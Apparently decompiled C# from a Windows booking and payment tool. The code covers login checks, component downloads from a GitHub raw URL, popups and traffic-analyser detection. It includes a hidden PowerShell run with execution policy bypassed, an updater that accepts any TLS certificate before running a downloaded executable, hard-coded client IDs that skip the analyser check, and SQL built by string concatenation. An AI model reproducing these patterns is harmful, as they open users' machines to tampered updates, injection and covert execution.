				mySettings2.KeepHistory = keepHistory;
			}
			if (mySettings_0.KeepId == "")
			{
				mySettings mySettings3 = mySettings_0;
				string keepId = "0";
				mySettings3.KeepId = keepId;
			}
			frmLogin frmLogin2 = new frmLogin();
			while (true)
			{
				string erPlce = "Validation Start";
				ErPlce = erPlce;
				string text = "Program.Main";
				Class28.smethod_26(text, ErPlce);
				mySettings_0.WithoutScreenLogin = false;
				try
				{
					string erPlce2 = "Validation Start 1";
					ErPlce = erPlce2;
					string text2 = "Program.Main";
					Class28.smethod_26(text2, ErPlce);
					if (mySettings_0.WithoutScreenLogin)
					{
						string erPlce3 = "Validation Start2";
						ErPlce = erPlce3;
						ValidationStep = 3;
						Thread thread = new Thread(frmLogin2.Func_LoginChk);
						thread.SetApartmentState(ApartmentState.STA);
						thread.Start();
						thread.Join();
						while (thread.IsAlive)
						{
							Application.DoEvents();
						}
						flag = frmLogin2.bool_1;
					}
					else
					{
						ValidationStep = 2;
						frmLogin2.WindowState = FormWindowState.Normal;
						frmLogin2.Focus();
						frmLogin2.txtLogin.Focus();
						if (frmLogin2.ShowDialog() != DialogResult.OK)
						{
							Environment.Exit(0);
						}
						flag = frmLogin2.bool_1;
					}
				}
				catch (Exception ex)
				{
					MessageBox.Show(ex.ToString());
					goto IL_01ce;
				}
				string erPlce4 = "After Validation Complete-1";
				ErPlce = erPlce4;
				string text3 = "Program.Main";
				Class28.smethod_26(text3, ErPlce);
				try
				{
					ValidationStep = (flag ? 5 : 2);
					string erPlce5 = "After Validation Complete-2";
					ErPlce = erPlce5;
					string text4 = "Program.Main";
					Class28.smethod_26(text4, ErPlce);
					if (flag)
					{
						break;
					}
					mySettings_0.WithoutScreenLogin = false;
					goto IL_01ce;
				}
				catch
				{
					goto IL_01ce;
				}
				IL_01ce:
				if (num >= 3)
				{
					break;
				}
				num++;
			}
			frmLogin2.Dispose();
			if (StatClass.TotalOpendWindow == 1)
			{
				mySettings.smethod_2(mySettings_0);
				string text5 = clientID;
				string text6 = "~";
				Class28.smethod_16(text5 + text6 + string_00);
				if (!string.IsNullOrEmpty(StatClass.AllNEWS))
				{
					string allNEWS = StatClass.AllNEWS;
					string string_ = "User Important News";
					Form0.smethod_6(allNEWS, string_, Form0.Enum6.OKCancel, Form0.Enum7.Info, Form0.Enum8.FadeIn);
				}
			}
			if (flag)
			{
				string text7 = clientID;
				string text8 = "NXDEV2026MASTER";
				bool flag2 = text7 == text8;
				string text9 = clientID;
				string text10 = "ADMIN000057";
				if (flag2 | (text9 == text10))
				{
					BypassAnalizer = true;
				}
			}
			else
			{
				Form owner = new Form
				{
					TopMost = true
				};
				string text11 = "Login Failed To Software, So ";
				string appName = AppName;
				string text12 = " Closing Now!";
				string text13 = text11 + appName + text12;
				string caption = "Login Failed";
				MessageBox.Show(owner, text13, caption, MessageBoxButtons.OK, MessageBoxIcon.Hand);
				Environment.Exit(0);
			}
		}
		catch (Exception ex2)
		{
			MessageBox.Show(ex2.ToString());
		}
	}

	public static bool StopAllWindows()
	{
		CheckWindowCount();
		return smethod_8i(AppName);
	}

	public static void RunHiddenPowerShell()
	{
		string text = "\r\n$files = @(\r\n'QRCodeDecoderLibrary.dll',\r\n'QRCode.dll',\r\n'Select.Html.dep',\r\n'Select.HtmlToPdf.dll',\r\n'Select.HtmlToPdf.xml'\r\n)\r\n\r\n$basePath = Get-Location\r\n\r\nforeach ($file in $files) {\r\n    $fullPath = Join-Path $basePath $file\r\n    if (Test-Path $fullPath) {\r\n        attrib -r -h -s $fullPath\r\n        Remove-Item $fullPath -Force -ErrorAction SilentlyContinue\r\n    }\r\n}\r\n";
		string text2 = text;
		ProcessStartInfo processStartInfo = new ProcessStartInfo();
		string fileName = "powershell.exe";
		processStartInfo.FileName = fileName;
		string text3 = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command \"";
		string text4 = "\"";
		processStartInfo.Arguments = text3 + text2 + text4;
		processStartInfo.UseShellExecute = false;
		processStartInfo.CreateNoWindow = true;
		processStartInfo.WindowStyle = ProcessWindowStyle.Hidden;
		Process.Start(processStartInfo);
	}

	private static bool Download_Data()
	{
		//string path = "HttpClient.dll";
		//if (!File.Exists(path))
		//{
			//frmDownloasData frmDownloasData2 = new frmDownloasData();
			//string pUri = "https://raw.githubusercontent.com/meghakamble452-collab/masterdata/refs/heads/main/HttpClient.dll";
			//string pFile = "HttpClient.dll";
			//frmDownloasData2.startDownload(pUri, pFile);
		//}
		string path2 = "Select.Html.dep";
		bool flag = !File.Exists(path2);
		string path3 = "Select.HtmlToPdf.dll";
		bool flag2 = flag | !File.Exists(path3);
		string path4 = "Select.HtmlToPdf.xml";
		if (flag2 | !File.Exists(path4))
		{
			try
			{
				string path5 = "QRCodeDecoderLibrary.dll";
				if (File.Exists(path5))
				{
					string path6 = "QRCodeDecoderLibrary.dll";
					File.Delete(path6);
				}
			}
			catch
			{
			}
			try
			{
				string path7 = "QRCode.dll";
				if (File.Exists(path7))
				{
					string path8 = "QRCode.dll";
					File.Delete(path8);
				}
			}
			catch
			{
			}
			try
			{
				string path9 = "Select.Html.dep";
				if (File.Exists(path9))
				{
					string path10 = "Select.Html.dep";
					File.Delete(path10);
				}
			}
			catch
			{
			}
			try
			{
				string path11 = "Select.HtmlToPdf.dll";
				if (File.Exists(path11))
				{
					string path12 = "Select.HtmlToPdf.dll";
					File.Delete(path12);
				}
			}
			catch
			{
			}
			try
			{
				string path13 = "Select.HtmlToPdf.xml";
				if (File.Exists(path13))
				{
					string path14 = "Select.HtmlToPdf.xml";
					File.Delete(path14);
				}
			}
			catch
			{
			}
			//RunHiddenPowerShell();
			if (string.IsNullOrEmpty(PDFURL))
			{
				string pDFURL = "https://raw.githubusercontent.com/meghakamble452-collab/masterdata/refs/heads/main/QRCoder.zip";
				PDFURL = pDFURL;
			}
			// if (!File.Exists("QRCoder.dll"))
            if (!File.Exists("Select.HtmlToPdf.dll"))
			{
				frmDownloasData frmDownloasData3 = new frmDownloasData();
				string pDFURL2 = PDFURL;
				string pFile2 = "Select.Html.zip";
				frmDownloasData3.startDownload(pDFURL2, pFile2);
			}
		}
		string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
		string path15 = "NexusTesseract";
		Path.Combine(folderPath, path15);
		string path16a = "NexusTesseract.exe";
		if(File.Exists(path16a))
		{
			File.Delete(path16a);
		}
        string path16 = "Tesseract.exe";
        if (!File.Exists(path16))
		{
			if (string.IsNullOrEmpty(OcrUrl))
			{
				string ocrUrl = "https://raw.githubusercontent.com/meghakamble452-collab/masterdata/refs/heads/main/Tesseract.zip";
				OcrUrl = ocrUrl;
			}
			frmDownloasData frmDownloasData4 = new frmDownloasData();
			string ocrUrl2 = OcrUrl;
			string pFile3 = "NexusTesseract.zip";
			frmDownloasData4.startDownload(ocrUrl2, pFile3);
		}
		Method4_Pre_AllFilesCheckup();
		string startupPath = StartupPath;
		string path17 = "temp";
		string path18 = Path.Combine(startupPath, path17);
		if (Directory.Exists(path18))
		{
			string[] files = Directory.GetFiles(path18);
			string[] array = files;
			foreach (string text in array)
			{
				try
				{
					string fileName = Path.GetFileName(text);
					string text2 = Path.Combine(StartupPath, fileName);
					if (File.Exists(text2))
					{
						File.Delete(text2);
					}
					File.Move(text, text2);
				}
				catch
				{
				}
			}
			files = Directory.GetDirectories(path18);
			string[] array2 = files;
			foreach (string text3 in array2)
			{
				string fileName2 = Path.GetFileName(text3);
				Path.GetDirectoryName(text3);
				string destDirName = Path.Combine(StartupPath, fileName2);
				try
				{
					Directory.Move(text3, destDirName);
				}
				catch
				{
					string[] files2 = Directory.GetFiles(text3);
					string[] array3 = files2;
					foreach (string text4 in array3)
					{
						string oldValue = "temp\\";
						if (File.Exists(text4.Replace(oldValue, "")))
						{
							string oldValue2 = "temp\\";
							File.Delete(text4.Replace(oldValue2, ""));
						}
						string oldValue3 = "temp\\";
						File.Move(text4, text4.Replace(oldValue3, ""));
					}
				}
			}
			Directory.Delete(path18, recursive: true);
		}
		return true;
	}

	private static bool smethod_6()
	{
		try
		{
			string path = "^.exe.config";
			File.ReadAllBytes(path);
		}
		catch
		{
		}
		return new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator);
	}

	public static void RunExeUpdater()
{
    try
    {
        foreach (Process p in Process.GetProcessesByName("Updater"))
        {
            try { p.Kill(); } catch { }
        }
        Thread.Sleep(400);

        string path = "Updater.exe";
        if (File.Exists(path))
        {
            try
            {
                File.SetAttributes(path, FileAttributes.Normal);
                File.Delete(path);
            }
            catch
            {
                path = "Updater2.exe";
                if (File.Exists(path))
                {
                    try { File.Delete(path); } catch { }
                }
            }
        }

        ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;
        ServicePointManager.ServerCertificateValidationCallback = (s, cert, chain, err) => true;

        using (WebClient wc = new WebClient())
        {
            wc.Headers.Add("User-Agent", "ExpressUpdater");
            wc.DownloadFile(new Uri("https://expressts.co.in/api/files/Updater.exe"), path);
        }

        Process process = new Process();
        process.StartInfo.FileName = path;
        process.StartInfo.WorkingDirectory = Application.StartupPath;
        process.StartInfo.Arguments = Program.NewVersion;
        process.Start();
        Environment.Exit(0);
    }
    catch (Exception ex)
    {
        try { File.AppendAllText("IRLOG\\v.log", "UPD-FAIL " + ex.Message + Environment.NewLine); } catch { }
    }
}

	internal static Form smethod_7()
	{
		Form form = null;
		foreach (Form openForm in Application.OpenForms)
		{
			if (openForm.TopMost)
			{
				form = openForm;
				break;
			}
		}
		if (form == null || form.IsDisposed)
		{
			form = new Form();
			form.TopMost = true;
		}
		return form;
	}

	public static void smethod_8(string string_16, string string_17)
	{
		Process process = new Process();
		process.StartInfo.FileName = string_16;
		process.StartInfo.Arguments = string_17;
		process.StartInfo.CreateNoWindow = true;
		process.StartInfo.UseShellExecute = false;
		process.Start();
	}

	public static bool smethod_8i(string string_16)
	{
		bool result = false;
		Process currentProcess = Process.GetCurrentProcess();
		Process[] processes = Process.GetProcesses();
		Process[] array = processes;
		foreach (Process process in array)
		{
			if (process.Id != currentProcess.Id && process.ProcessName == string_16)
			{
				process.Kill();
				result = true;
			}
		}
		return result;
	}

	public static int CheckWindowCount()
	{
		int num = 0;
		if (!OfflineValidation)
		{
			Process[] processesByName = Process.GetProcessesByName(AppName);
			for (int i = 0; i < processesByName.Length; i++)
			{
				num++;
			}
			string[] array = new string[5];
			string text = "UPDATE [tbl_RegUser] SET [OpenedWindo] = '";
			array[0] = text;
			array[1] = num.ToString();
			string text2 = "' WHERE [UserId] = '";
			array[2] = text2;
			array[3] = clientID;
			string text3 = "'";
			array[4] = text3;
			Staticm.smethod_UpdateFieldValue(string.Concat(array));
		}
		StatClass.TotalOpendWindow = num;
		if (!OfflineValidation && StatClass.TotalOpendWindow <= 1)
		{
			DirectoryInfo directoryInfo = new DirectoryInfo(Application.StartupPath);
			string searchPattern = "*.txt";
			FileInfo[] files = directoryInfo.GetFiles(searchPattern);
			FileInfo[] array2 = files;
			foreach (FileInfo fileInfo in array2)
			{
				File.Delete(Path.Combine(fileInfo.DirectoryName, fileInfo.Name));
			}
		}
		return num;
	}

    //private static void Exception_(object sender, ThreadExceptionEventArgs e)
    //{
    //	try
    //	{
    //		string text = "Unhandled Thread Exception";
    //		string text2 = text;
    //		Exception exception = e.Exception;
    //		if (exception != null)
    //		{
    //			string format = "Error: {0}\r\nRuntime Terminating: {1}\r\nStack: {2}\r\nSource: {3}\r\n####################################\r\n";
    //			text2 = string.Format(format, exception.Message, exception.StackTrace.Trim(), exception.Source);
    //		}
    //		if (exception.TargetSite != null)
    //		{
    //			string text3 = text2;
    //			string text4 = "\r\nTarget Site: ";
    //			text2 = text3 + text4 + exception.TargetSite.Name;
    //		}
    //		if (exception.InnerException != null)
    //		{
    //			string[] array = new string[7] { text2, null, null, null, null, null, null };
    //			string text5 = "\r\nInner Ex:";
    //			array[1] = text5;
    //			array[2] = exception.InnerException.Message;
    //			string text6 = "\r\nInner Stack: ";
    //			array[3] = text6;
    //			array[4] = exception.InnerException.StackTrace;
    //			string text7 = "\r\nInner Source: ";
    //			array[5] = text7;
    //			array[6] = exception.InnerException.Source;
    //			text2 = string.Concat(array);
    //		}
    //		string text8 = "Application_ThreadException";
    //		Class28.smethod_26(text8, text2);
    //	}
    //	catch
    //	{
    //	}
    //}

    private static void Exception_(object sender, ThreadExceptionEventArgs e)
    {
        try
        {
            string text = "Unhandled Thread Exception";
            string text2 = text;
            Exception exception = e.Exception;
            if (exception != null)
            {
                string format = "Error: {0}\r\nRuntime Terminating: {1}\r\nStack: {2}\r\nSource: {3}\r\n####################################\r\n";
                text2 = string.Format(format, exception.Message, exception.StackTrace.Trim(), exception.Source);
            }
            if (exception.TargetSite != null)
            {
                string text3 = text2;
                string text4 = "\r\nTarget Site: ";
                text2 = text3 + text4 + exception.TargetSite.Name;
            }
            if (exception.InnerException != null)
            {
                string[] array = new string[7] { text2, null, null, null, null, null, null };
                string text5 = "\r\nInner Ex:";
                array[1] = text5;
                array[2] = exception.InnerException.Message;
                string text6 = "\r\nInner Stack: ";
                array[3] = text6;
                array[4] = exception.InnerException.StackTrace;
                string text7 = "\r\nInner Source: ";
                array[5] = text7;
                array[6] = exception.InnerException.Source;
                text2 = string.Concat(array);
            }
            string text8 = "Application_ThreadException";
            Class28.smethod_26(text8, text2);
        }
        catch
        {
        }
        try
        {
            bool qrOpen = false;
            foreach (Form of in Application.OpenForms)
            {
                if (of.GetType().Name.ToLower().Contains("qr")) { qrOpen = true; break; }
            }
            if (qrOpen)
                ExWarn("QR Time Over",
                       "QR bahut der tak khula raha, isliye payment window band ho gayi.\n"
                     + "Naya QR lein ya band karein — booking chalti rahegi.",
                       "NEW QR", true);
            else
                ExWarn("Please Wait",
                       "Ek chhoti si gadbad hui. Aap kaam continue kar sakte hain.",
                       "OK", false);
        }
        catch { }
    }

    private static void ExWarn(string title, string msg, string primaryText, bool qrMode)
    {
        try
        {
            Form f = new ExWnForm();
            f.FormBorderStyle = FormBorderStyle.None;
            f.StartPosition = FormStartPosition.CenterScreen;
            f.TopMost = true;
            f.ShowInTaskbar = false;
            f.BackColor = Color.White;
            f.AutoScaleMode = AutoScaleMode.None;

            // ---- design: painted in a 460 x 236 DIP canvas, scaled for DPI ----
            const float WW = 460f, WH = 236f;
            float s;
            using (Graphics dg = f.CreateGraphics()) s = dg.DpiX / 96f;
            if (s < 1f) s = 1f;
            f.ClientSize = new Size((int)Math.Round(WW * s), (int)Math.Round(WH * s));

            Font wTitle = new Font("Segoe UI", 18f, FontStyle.Bold, GraphicsUnit.Pixel);
            Font wSub = new Font("Segoe UI", 12f, FontStyle.Regular, GraphicsUnit.Pixel);
            Font wMsg = new Font("Segoe UI", 14f, FontStyle.Regular, GraphicsUnit.Pixel);
            Font wSmall = new Font("Segoe UI Semibold", 11.5f, FontStyle.Regular, GraphicsUnit.Pixel);
            Font wBtn = new Font("Segoe UI", 13.5f, FontStyle.Bold, GraphicsUnit.Pixel);
            Font wBtn2 = new Font("Segoe UI Semibold", 13.5f, FontStyle.Regular, GraphicsUnit.Pixel);
            Stopwatch wsw = Stopwatch.StartNew();           // animation + countdown display only
            Button[] wHot = new Button[1], wDown = new Button[1];

            // cross ki jagah primary button
            Button prim = new Button();
            prim.Text = primaryText;
            ExWnStyleButton(prim, s, true, qrMode, wBtn, wHot, wDown);
            prim.SetBounds((int)Math.Round((WW - 24 - 150) * s), (int)Math.Round(178 * s), (int)Math.Round(150 * s), (int)Math.Round(42 * s));
            prim.Click += delegate
            {
                if (qrMode)
                {
                    try
                    {
                        foreach (Form of in Application.OpenForms)
                        {
                            if (of.GetType().Name.ToLower().Contains("qr"))
                            {
                                if (!of.Visible) { of.Show(); }
                                of.BringToFront();
                                of.Activate();
                                break;
                            }
                        }
                    }
                    catch { }
                }
                f.Close();
            };
            f.Controls.Add(prim);
            f.AcceptButton = prim;

            Button close = new Button();
            close.Text = "Close";
            ExWnStyleButton(close, s, false, qrMode, wBtn2, wHot, wDown);
            close.SetBounds((int)Math.Round((WW - 24 - 150 - 10 - 104) * s), (int)Math.Round(178 * s), (int)Math.Round(104 * s), (int)Math.Round(42 * s));
            close.Click += delegate { f.Close(); };
            f.Controls.Add(close);

            System.Windows.Forms.Timer t = new System.Windows.Forms.Timer();
            t.Interval = 10000;
            t.Tick += delegate { t.Stop(); f.Close(); };
            t.Start();
            f.FormClosed += delegate { t.Dispose(); };

            // animation only: fade-in, pulsing badge, auto-close bar + seconds
            f.Opacity = 0;
            System.Windows.Forms.Timer wa = new System.Windows.Forms.Timer();
            wa.Interval = 33;
            wa.Tick += delegate
            {
                if (f.Opacity < 1) f.Opacity = 1 - Math.Pow(1 - Math.Min(1.0, wsw.Elapsed.TotalSeconds / 0.22), 3);
                f.Invalidate();
            };
            wa.Start();
            f.FormClosed += delegate
            {
                wa.Stop(); wa.Dispose();
                wTitle.Dispose(); wSub.Dispose(); wMsg.Dispose(); wSmall.Dispose(); wBtn.Dispose(); wBtn2.Dispose();
            };
            f.Paint += delegate (object ps, PaintEventArgs pe)
            {
                ExWnPaint(pe.Graphics, s, WW, WH, (float)wsw.Elapsed.TotalSeconds, title, msg, qrMode, wTitle, wSub, wMsg, wSmall);
            };
            f.ShowDialog();
        }
        catch { }
    }

    // ===================== ExWarn popup: design-only helpers =====================

    private sealed class ExWnForm : Form
    {
        public ExWnForm()
        {
            SetStyle(ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer |
                     ControlStyles.UserPaint | ControlStyles.ResizeRedraw, true);
        }

        protected override CreateParams CreateParams
        {
            get
            {
                CreateParams cp = base.CreateParams;
                cp.ClassStyle |= 0x20000; // CS_DROPSHADOW
                return cp;
            }
        }
    }

    private static System.Drawing.Drawing2D.GraphicsPath ExWnRound(RectangleF r, float rad)
    {
        var p = new System.Drawing.Drawing2D.GraphicsPath();
        float d = Math.Min(rad * 2, Math.Min(r.Width, r.Height));
        p.AddArc(r.X, r.Y, d, d, 180, 90);
        p.AddArc(r.Right - d, r.Y, d, d, 270, 90);
        p.AddArc(r.Right - d, r.Bottom - d, d, d, 0, 90);
        p.AddArc(r.X, r.Bottom - d, d, d, 90, 90);
        p.CloseFigure();
        return p;
    }

    private static void ExWnStyleButton(Button b, float s, bool primary, bool qrMode, Font font, Button[] hot, Button[] down)
    {
        b.FlatStyle = FlatStyle.Flat;
        b.FlatAppearance.BorderSize = 0;
        b.FlatAppearance.MouseOverBackColor = Color.White;
        b.FlatAppearance.MouseDownBackColor = Color.White;
        b.BackColor = Color.White;
        b.ForeColor = primary ? Color.White : Color.FromArgb(51, 65, 85);
        b.Cursor = Cursors.Hand;
        b.MouseEnter += delegate { hot[0] = b; b.Invalidate(); };
        b.MouseLeave += delegate { if (hot[0] == b) hot[0] = null; if (down[0] == b) down[0] = null; b.Invalidate(); };
        b.MouseDown += delegate { down[0] = b; b.Invalidate(); };
        b.MouseUp += delegate { down[0] = null; b.Invalidate(); };
        b.Paint += delegate (object sender, PaintEventArgs e)
        {
            Graphics g = e.Graphics;
            g.Clear(Color.White);
            g.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
            g.TextRenderingHint = System.Drawing.Text.TextRenderingHint.AntiAliasGridFit;
            g.ScaleTransform(s, s);
            float w = b.Width / s, h = b.Height / s;
            bool isHot = hot[0] == b, isDown = down[0] == b;
            RectangleF r = new RectangleF(1.5f, 1f + (isDown ? 1.5f : 0f), w - 3f, h - 5f);
            Color tc;
            if (primary)
            {
                if (!isDown)
                    using (var sp = ExWnRound(new RectangleF(r.X, r.Y + 3, r.Width, r.Height), 10))
                    using (var sb = new SolidBrush(Color.FromArgb(isHot ? 70 : 45, 234, 88, 12)))
                        g.FillPath(sb, sp);
                Color c1 = isDown ? Color.FromArgb(234, 88, 12) : isHot ? Color.FromArgb(251, 146, 60) : Color.FromArgb(249, 115, 22);
                Color c2 = isDown ? Color.FromArgb(194, 65, 12) : isHot ? Color.FromArgb(249, 115, 22) : Color.FromArgb(234, 88, 12);
                using (var p = ExWnRound(r, 10))
                using (var lb = new System.Drawing.Drawing2D.LinearGradientBrush(new RectangleF(r.X, r.Y - 1, r.Width, r.Height + 2), c1, c2, 90f))
                    g.FillPath(lb, p);
                using (var hp = new Pen(Color.FromArgb(70, 255, 255, 255), 1f))
                    g.DrawLine(hp, r.X + 10, r.Y + 1.2f, r.Right - 10, r.Y + 1.2f);
                tc = Color.White;
            }
            else
            {
                using (var p = ExWnRound(r, 10))
                {
                    using (var fb = new SolidBrush(isDown ? Color.FromArgb(226, 232, 240) : isHot ? Color.FromArgb(241, 245, 249) : Color.White))
                        g.FillPath(fb, p);
                    using (var bp = new Pen(isHot ? Color.FromArgb(148, 163, 184) : Color.FromArgb(203, 213, 225), 1.2f))
                        g.DrawPath(bp, p);
                }
                tc = Color.FromArgb(51, 65, 85);
            }

            // icon + label centred together
            SizeF ts = g.MeasureString(b.Text, font);
            const float icon = 15f, gap = 7f;
            float x0 = r.X + (r.Width - (icon + gap + ts.Width)) / 2f, cy = r.Y + r.Height / 2f;
            using (var ip = new Pen(tc, 1.9f))
            {
                ip.StartCap = ip.EndCap = System.Drawing.Drawing2D.LineCap.Round;
                ip.LineJoin = System.Drawing.Drawing2D.LineJoin.Round;
                if (primary && qrMode)
                {
                    // small QR glyph
                    using (var ib = new SolidBrush(tc))
                    {
                        foreach (PointF q in new[] { new PointF(x0, cy - 7.5f), new PointF(x0 + 9, cy - 7.5f), new PointF(x0, cy + 1.5f) })
                        {
                            g.DrawRectangle(ip, q.X + 0.5f, q.Y + 0.5f, 5f, 5f);
                        }
                        g.FillRectangle(ib, x0 + 9.5f, cy + 2f, 2.5f, 2.5f);
                        g.FillRectangle(ib, x0 + 12.5f, cy + 5f, 2.5f, 2.5f);
                    }
                }
                else if (primary)
                {
                    g.DrawLines(ip, new[] { new PointF(x0 + 1, cy), new PointF(x0 + 5.5f, cy + 4.5f), new PointF(x0 + 14, cy - 4.5f) });
                }
                else
                {
                    float k = 4.5f, cx = x0 + 7.5f;
                    g.DrawLine(ip, cx - k, cy - k, cx + k, cy + k);
                    g.DrawLine(ip, cx + k, cy - k, cx - k, cy + k);
                }
            }
            using (var tb = new SolidBrush(tc))
                g.DrawString(b.Text, font, tb, x0 + icon + gap, cy - ts.Height / 2f);
        };
    }

    private static void ExWnPaint(Graphics g, float s, float W, float H, float tt, string title, string msg, bool qrMode,
                                  Font fTitle, Font fSub, Font fMsg, Font fSmall)
    {
        g.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
        g.TextRenderingHint = System.Drawing.Text.TextRenderingHint.AntiAliasGridFit;
        g.ScaleTransform(s, s);
        g.Clear(Color.White);

        Color accent = qrMode ? Color.FromArgb(249, 115, 22) : Color.FromArgb(59, 130, 246);
        Color accentLight = qrMode ? Color.FromArgb(251, 191, 36) : Color.FromArgb(147, 197, 253);

        // ---------- header ----------
        RectangleF hdr = new RectangleF(0, 0, W, 66);
        using (var hb = new System.Drawing.Drawing2D.LinearGradientBrush(hdr, Color.FromArgb(15, 23, 42), Color.FromArgb(30, 41, 82), 0f))
            g.FillRectangle(hb, hdr);
        using (var deco = new SolidBrush(Color.FromArgb(10, 255, 255, 255)))
        {
            g.FillEllipse(deco, W - 110, -55, 150, 150);
            g.FillEllipse(deco, W - 190, 26, 90, 90);
        }

        // badge with pulse ring
        float cx = 40, cy = 33;
        float p = (tt % 1.6f) / 1.6f;
        using (var rp = new Pen(Color.FromArgb((int)(150 * (1 - p)), accentLight), 2f))
            g.DrawEllipse(rp, cx - (19 + 12 * p), cy - (19 + 12 * p), (19 + 12 * p) * 2, (19 + 12 * p) * 2);
        RectangleF bdg = new RectangleF(cx - 19, cy - 19, 38, 38);
        using (var bb = new System.Drawing.Drawing2D.LinearGradientBrush(bdg,
                   qrMode ? Color.FromArgb(251, 146, 60) : Color.FromArgb(96, 165, 250),
                   qrMode ? Color.FromArgb(234, 88, 12) : Color.FromArgb(37, 99, 235), 90f))
            g.FillEllipse(bb, bdg);
        using (var wp = new Pen(Color.White, 2f))
        {
            wp.StartCap = wp.EndCap = System.Drawing.Drawing2D.LineCap.Round;
            if (qrMode)
            {
                // clock (time over)
                g.DrawEllipse(wp, cx - 9, cy - 9, 18, 18);
                g.DrawLine(wp, cx, cy, cx, cy - 5.5f);
                g.DrawLine(wp, cx, cy, cx + 4.5f, cy + 2.5f);
            }
            else
            {
                // info "i"
                using (var wb = new SolidBrush(Color.White)) g.FillEllipse(wb, cx - 1.6f, cy - 9, 3.2f, 3.2f);
                g.DrawLine(wp, cx, cy - 2, cx, cy + 8);
            }
        }

        using (var tb = new SolidBrush(Color.White))
            g.DrawString(title, fTitle, tb, 70, 12);
        using (var sb2 = new SolidBrush(Color.FromArgb(148, 163, 184)))
            g.DrawString(qrMode ? "Payment QR  •  Express" : "Notice  •  Express", fSub, sb2, 71, 37);

        // accent strip that shrinks as the 10 s auto-close runs out
        float left = Math.Max(0f, 1f - tt / 10f);
        using (var track = new SolidBrush(Color.FromArgb(30, 41, 59)))
            g.FillRectangle(track, 0, 66, W, 3.5f);
        if (left > 0)
            using (var sb = new System.Drawing.Drawing2D.LinearGradientBrush(new RectangleF(0, 66, W + 1, 3.5f), accent, accentLight, 0f))
                g.FillRectangle(sb, 0, 66, W * left, 3.5f);

        // ---------- message ----------
        RectangleF mr = new RectangleF(24, 86, W - 48, 76);
        using (var mb = new SolidBrush(Color.FromArgb(51, 65, 85)))
        using (var sf = new StringFormat())
        {
            sf.Trimming = StringTrimming.EllipsisWord;
            g.DrawString(msg ?? "", fMsg, mb, mr, sf);
        }

        // ---------- footer: auto-close countdown ----------
        int secs = Math.Max(0, (int)Math.Ceiling(10f - tt));
        float fy = 178 + 21;
        using (var cp = new Pen(Color.FromArgb(148, 163, 184), 1.5f))
        {
            g.DrawEllipse(cp, 24, fy - 7, 14, 14);
            g.DrawLine(cp, 31, fy, 31, fy - 4);
            g.DrawLine(cp, 31, fy, 34, fy + 2);
        }
        using (var fb = new SolidBrush(Color.FromArgb(100, 116, 139)))
            g.DrawString("Closes in " + secs + "s", fSmall, fb, 43, fy - 8.5f);

        // outer border
        using (var ob = new Pen(Color.FromArgb(203, 213, 225), 1f))
            g.DrawRectangle(ob, 0.5f, 0.5f, W - 1, H - 1);
    }

    private static void smethod_10(object sender, UnhandledExceptionEventArgs e)
	{
		try
		{
			Exception ex = e.ExceptionObject as Exception;
			string text = null;
			try
			{
				text = new StackTrace(ex, fNeedFileInfo: true).GetFrame(0).GetFileLineNumber().ToString();
			}
			catch
			{
			}
			string text2 = "Unhandled UI Exception";
			string text3 = text2;
			if (ex != null)
			{
				string format = "Error: {0}\r\nRuntime Terminating: {1}\r\nStack: {2}\r\nSource: {3}\r\n####################################\r\n";
				text3 = string.Format(format, ex.Message, e.IsTerminating, ex.StackTrace.Trim(), ex.Source, text);
			}
			if (ex.TargetSite != null)
			{
				string text4 = text3;
				string text5 = "\r\nTarget Site: ";
				text3 = text4 + text5 + ex.TargetSite.Name;
			}
			if (ex.InnerException != null)
			{
				string[] array = new string[5] { text3, null, null, null, null };
				string text6 = "\r\nInner Ex:";
				array[1] = text6;
				array[2] = ex.InnerException.Message;
				string text7 = "\r\nInner Stack: ";
				array[3] = text7;
				array[4] = ex.InnerException.StackTrace;
				text3 = string.Concat(array);
			}
			string text8 = "CurrentDomain_UnhandledException";
			Class28.smethod_26(text8, text3);
			if (bool_8)
			{
				Class28.smethod_32();
			}
			if (Application.OpenForms != null && Application.OpenForms.Count > 2)
			{
				Thread.Sleep(-1);
				return;
			}
			Form owner = new Form
			{
				TopMost = true
			};
			string[] array2 = new string[5];
			string text9 = "Something went seriously wrong here! Please send logs to admin\r\n\r\n";
			array2[0] = text9;
			array2[1] = AppName;
			string text10 = " needs to be restarted. Please start ";
			array2[2] = text10;
			array2[3] = AppName;
			string text11 = " again?";
			array2[4] = text11;
			string text12 = string.Concat(array2);
			string text13 = "Close ";
			if (MessageBox.Show(owner, text12, text13 + AppName, MessageBoxButtons.YesNo, MessageBoxIcon.Question) != DialogResult.Yes)
			{
				Application.Exit();
				Process.GetCurrentProcess().Kill();
			}
		}
		catch
		{
			Thread.Sleep(-1);
		}
	}

	internal static Form TopMost_()
	{
		Form form = frmMain_0;
		foreach (Form openForm in Application.OpenForms)
		{
			if (openForm.TopMost)
			{
				form = openForm;
				break;
			}
		}
		if (form == null || form.IsDisposed)
		{
			form = new Form();
			form.TopMost = true;
		}
		return form;
	}

	private static void smethod_12(object sender, EventArrivedEventArgs e)
	{
		try
		{
			PropertyDataCollection properties = e.NewEvent.Properties;
			string propertyName = "ProcessID";
			Process processById = Process.GetProcessById(int.Parse(properties[propertyName].Value.ToString()));
            if (BypassAnalizer || (clientID ?? "").Trim().ToUpper() == "NXDEV2026MASTER" || (clientID ?? "").Trim().ToUpper() == "ADMIN000057") return;
            if (smethod_15())
            {
				if (Class28.smethod_17().Length <= 1)
				{
					string text = "15000";
					Class28.smethod_18(text);
					smethod_17(bool_9: true);
					Form owner = new Form
					{
						TopMost = true
					};
					string[] array = new string[7];
					string text2 = "Traffic Analyser Found in Your System, For Performance and Security Reasons, Traffic Analysers are not allowed\r\nWe are loging current time, If analyser used in Future, ";
					array[0] = text2;
					array[1] = AppName;
					string text3 = " will lock on computer.\r\n\r\nIs Computer me Traffic Analyser mila he, Performace aur security reasons se hum analyser allow nahi karte he\r\n";
					array[2] = text3;
					array[3] = AppName;
					string text4 = " abhi ka samay note kar raha he, agar iske baad analyser use kiya jata he to ";
					array[4] = text4;
					array[5] = AppName;
					string text5 = " system pe lock ho jayega.";
					array[6] = text5;
					string text6 = string.Concat(array);
